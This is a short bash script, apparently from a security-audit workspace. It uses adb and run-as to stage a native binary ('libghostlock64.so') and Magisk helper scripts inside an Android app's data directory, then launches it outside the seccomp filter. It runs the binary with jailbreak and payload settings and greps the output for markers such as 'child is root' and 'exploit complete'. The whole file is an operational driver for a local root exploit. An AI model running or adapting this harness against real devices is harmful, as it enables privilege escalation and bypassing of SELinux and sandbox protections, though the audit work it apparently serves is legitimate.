#!/usr/bin/env bash
# Run the single runner as the APP's uid via run-as:  uid 10096, Seccomp=0,
# SELinux u:r:runas_app:s0.  This is the third domain -- same uid as the real
# app domain, but WITHOUT the seccomp filter, and with the payload's stdout
# captured on the PC (durable across a panic, unlike logcat).
#   usage: direct-runas.sh <tag> [runner]
export MSYS_NO_PATHCONV=1
set -u
SER="-s C101X36101815"
W="E:/Users/Documents/Agent Workspace/security-audit/work"
TAG="${1:?usage: direct-runas.sh <tag> [runner]}"
RUNNER="${2:-$W/gl234}"
P=io.github.ghostlock.dace
D=/data/user_de/0/$P/files/gls

adb $SER shell "run-as $P mkdir -p files/gls" >/dev/null 2>&1
adb $SER shell "run-as $P sh -c 'cp /data/local/tmp/gls/libghostlock64.so files/gls/libghostlock64.so && chmod 755 files/gls/libghostlock64.so'" >/dev/null 2>&1
for f in from_app.sh glstage.sh magisk-enable.sh magisk.sh magisk_from_app.sh recipe.env; do
  adb $SER shell "run-as $P sh -c 'cp /data/local/tmp/$f files/gls/$f 2>/dev/null'" >/dev/null 2>&1
done
echo "[info] $(adb $SER shell "run-as $P ls -l files/gls/libghostlock64.so" | tr -d '\r')"
echo "[info] uptime=$(adb $SER shell 'cat /proc/uptime' | tr -d '\r' | awk '{print $1}') enforce=$(adb $SER shell 'cat /sys/fs/selinux/enforce' | tr -d '\r')"

adb $SER shell "run-as $P sh -c 'cd files/gls && H=\$PWD && \
GHOSTLOCK_HOME=\$H GHOSTLOCK_STATUS_FILE=\$H/jailbreak/status \
GHOSTLOCK_PAYLOAD_LOG=\$H/jailbreak/payload.log \
GHOSTLOCK_CORE=3 GHOSTLOCK_TASK_LEAK=1 ./libghostlock64.so'" > "$W/rn-$TAG.log" 2>&1
echo "[info] rc=$? lines=$(wc -l < "$W/rn-$TAG.log")"
grep -aE "cpu pair|owner pool|W1: SELinux|task override|mcast route won|Write 1|W2|child is root|exploit complete|skipping W3" "$W/rn-$TAG.log" | tail -18
